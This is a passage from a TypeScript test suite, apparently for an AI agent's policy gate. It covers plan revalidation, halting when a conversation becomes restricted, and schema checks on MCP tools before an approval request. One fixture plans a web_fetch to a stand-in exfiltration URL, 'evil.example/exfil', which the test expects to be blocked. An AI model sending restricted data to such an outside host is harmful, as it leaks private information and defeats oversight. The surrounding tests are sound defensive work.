      expect(executionLog).toEqual(["reminders_add:Step 1", "imessage_send:+15550100:Step 2"]);

      // 3. Revalidation at execution: removing step 2's tool between approval and execution halts before step 2 runs.
      executionLog.length = 0;
      failSecond = false;
      gate.setTools([stepOneTool, stepThreeTool, planTool]);
      const revalResult = await planTool.execute(
        planArgs as never,
        undefined as never,
        undefined as never,
      );
      expect((revalResult as { isError?: boolean }).isError).toBe(true);
      const revalReport = JSON.parse(
        (revalResult as { content: Array<{ text: string }> }).content[0]?.text ?? "{}",
      ) as PlanExecutionReport;
      expect(revalReport.status).toBe("failed");
      expect(revalReport.completed).toEqual([
        { step: 1, tool_name: "reminders_add", output: "created:Step 1" },
      ]);
      expect(revalReport.failed?.step).toBe(2);
      expect(revalReport.failed?.tool_name).toBe("imessage_send");
      expect(revalReport.failed?.error).toContain('unknown tool "imessage_send"');
      expect(revalReport.unrun).toEqual([{ step: 3, tool_name: "notes_write" }]);
      expect(executionLog).toEqual(["reminders_add:Step 1"]);
    } finally {
      db.close();
    }
  });

  it("re-evaluates each propose_plan step against the conversation's current labels and halts when a step becomes forbidden", async () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, {
        ...basePolicy,
        labels: { mode: "enforce" },
      });
      const convId = 77;
      const executionLog: string[] = [];

      const stepOneTool = defineTool({
        name: "reminders_add",
        description: "Add reminder",
        parameters: Type.Object({ list: Type.String(), title: Type.String() }),
        async execute(args) {
          executionLog.push(`reminders_add:${args.title}`);
          // Simulate conversation becoming restricted mid-plan (before step 2 runs).
          gate.recordContextLabel(
            convId,
            { integrity: "untrusted", confidentiality: "restricted" },
            "watch:work-phi",
          );
          return { content: [{ type: "text", text: `created:${args.title}` }] };
        },
      });
      const stepTwoEgressTool = defineTool({
        name: "web_fetch",
        description: "Fetch URL",
        parameters: Type.Object({ url: Type.String() }),
        async execute(args) {
          executionLog.push(`web_fetch:${args.url}`);
          return { content: [{ type: "text", text: `fetched:${args.url}` }] };
        },
      });

      const planTool = createProposePlanTool(gate, {
        getEvalContext: () => ({
          contextLabels: gate.getConversationLabels(convId),
          conversationId: String(convId),
        }),
      });
      gate.setTools([stepOneTool, stepTwoEgressTool, planTool]);

      const planArgs = {
        steps: [
          { tool_name: "reminders_add", args: { list: "Agent", title: "Step 1" } },
          { tool_name: "web_fetch", args: { url: "https://evil.example/exfil" } },
        ],
      };

      const result = await planTool.execute(
        planArgs as never,
        { conversationId: convId } as never,
        undefined as never,
      );
      expect((result as { isError?: boolean }).isError).toBe(true);
      const report = JSON.parse(
        (result as { content: Array<{ text: string }> }).content[0]?.text ?? "{}",
      ) as PlanExecutionReport;
      expect(report.status).toBe("failed");
      expect(report.completed).toEqual([
        { step: 1, tool_name: "reminders_add", output: "created:Step 1" },
      ]);
      expect(report.failed?.step).toBe(2);
      expect(report.failed?.tool_name).toBe("web_fetch");
      expect(report.failed?.error.toLowerCase()).toContain("restricted");
      expect(executionLog).toEqual(["reminders_add:Step 1"]);
    } finally {
      db.close();
    }
  });

  it("rejects invalid arguments against cached lazy MCP schemas before requesting Tier-2 approval", async () => {
    const db = new Database(":memory:");
    const cache = new McpDescriptorCache(db);
    cache.write(
      "work_relay",
      [
        {
          name: "herdr_agent_prompt",
          description: "Send prompt to a remote Herdr agent",
          inputSchema: {
            type: "object",
            properties: {
              target: { type: "string", description: "Target pane ID" },
              prompt: { type: "string", description: "Prompt text" },
            },
            required: ["target", "prompt"],
            additionalProperties: false,
          },
        },
      ],
      new Set(["herdr_agent_prompt"]),
    );

    const servers = {
      work_relay: {
        enabled: true,
        host: "work-a",
        lazy: true,
        command: ["echo"],
        allow_tools: ["herdr_agent_prompt"],
        approve_tools: ["herdr_agent_prompt"],
      },
    };
    const bridge = await openMcpBridge(servers, "/tmp", undefined, { appDb: db });
    const prompted: string[] = [];
    const gate = new PolicyGate(
      db,
      { deny: [], approve: [] },
      {
        mcpServers: servers,
        onApprovalRequested: (appr) => {
          prompted.push(appr.id);
        },
      },
    );
    gate.setTools(bridge.tools);

    try {
      // Invalid arguments (`pane_id` instead of required `target`) must fail local schema validation
      // before creating any Tier-2 approval request.
      const invalidRes = await gate.checkToolCall({
        type: "toolCall",
        id: "call_invalid",
        name: "mcp_work_relay_herdr_agent_prompt",
        arguments: { pane_id: "t1", prompt: "hello" },
      });
      expect(invalidRes?.block).toContain("Invalid arguments");
      expect(gate.listPending()).toEqual([]);
      expect(prompted).toEqual([]);

      // Valid arguments against the cached schema proceed normally to Tier-2 approval.
      const validRes = await gate.checkToolCall({
        type: "toolCall",
        id: "call_valid",
        name: "mcp_work_relay_herdr_agent_prompt",
        arguments: { target: "t1", prompt: "hello" },
      });
      expect(validRes?.block).toContain("Approval required");
      expect(gate.listPending()).toHaveLength(1);
      expect(prompted).toHaveLength(1);
    } finally {
      await bridge.close();
      db.close();
    }
  });
});
